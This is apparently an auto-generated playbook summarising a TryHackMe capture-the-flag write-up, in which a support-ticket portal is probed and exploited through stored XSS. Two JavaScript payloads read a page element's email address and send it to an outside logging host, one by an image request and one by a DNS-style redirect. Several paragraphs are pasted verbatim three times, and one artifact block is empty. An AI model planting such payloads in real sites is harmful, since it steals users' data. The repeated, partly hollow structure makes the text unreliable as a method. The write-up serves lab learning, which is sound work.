# That's The Ticket

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EE7E57A0F8501AC5`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/That's-The-Ticket/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/That's-The-Ticket/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Question 1: What is IT Supports email address? As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 2 ports are opened: Ports Open | Service 22 | OpenSSH 7.6p1 Ubuntu 80 | nginx 1.14.0 (Ubuntu)

## Concept

Question 1: What is IT Supports email address? As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 2 ports are opened: Ports Open | Service 22 | OpenSSH 7.6p1 Ubuntu 80 | nginx 1.14.0 (Ubuntu)

## Objective

Reproduce the documented solution for That's The Ticket and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Background
- HTTP on Port 80
- HTTP on Port 80 (command 2)
- HTTP on Port 80 (command 3)

## Tools

burpsuite

## Phases

### analysis: Background

IT Support are going to have a bad day, can you get into the admin account? Difficulty: Medium Overall difficulty for me: Easy

Documented artifact:
IT Support is going to have a really bad day today, but don't think they're stupid! They have really strict firewalls!

Using the IT support portal try and make your way into the admin account.

Hint: Our HTTP & DNS Logging tool on http://{target_ip} may come in useful!

### analysis: HTTP on Port 80

In the home page, we can see that we're able to login or register an account: /login: In the login page, I tried to authentication bypass with SQL injection, but no dice. Then I guess we'll have to register an account in /register: After we registered an account, we can create a ticket. I'll create a ticket for testing purposes: I also tried the IDOR, or Insecure Direct Object Reference, but when I reach /1, it redirects me to the home page. Now, why not test the message box is vulnerable to XSS

Documented artifact:

### analysis: HTTP on Port 80 (command 2)

In the home page, we can see that we're able to login or register an account: /login: In the login page, I tried to authentication bypass with SQL injection, but no dice. Then I guess we'll have to register an account in /register: After we registered an account, we can create a ticket. I'll create a ticket for testing purposes: I also tried the IDOR, or Insecure Direct Object Reference, but when I reach /1, it redirects me to the home page. Now, why not test the message box is vulnerable to XSS

Documented artifact:
var i=new Image;i.src="http://cab5af170585946566f5fc8d2578fdd1.log.tryhackme.tech/?"+document.getElementById('email').innerHTML;

### analysis: HTTP on Port 80 (command 3)

In the home page, we can see that we're able to login or register an account: /login: In the login page, I tried to authentication bypass with SQL injection, but no dice. Then I guess we'll have to register an account in /register: After we registered an account, we can create a ticket. I'll create a ticket for testing purposes: I also tried the IDOR, or Insecure Direct Object Reference, but when I reach /1, it redirects me to the home page. Now, why not test the message box is vulnerable to XSS

Documented artifact:

var i = document.getElementById('email').innerText;
i = i.replace('@', 'at')
i = i.replace('.', 'dot')
document.location = 'http://' + i + '.cab5af170585946566f5fc8d2578fdd1.log.tryhackme.tech/';

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/That's-The-Ticket/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/That's-The-Ticket/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
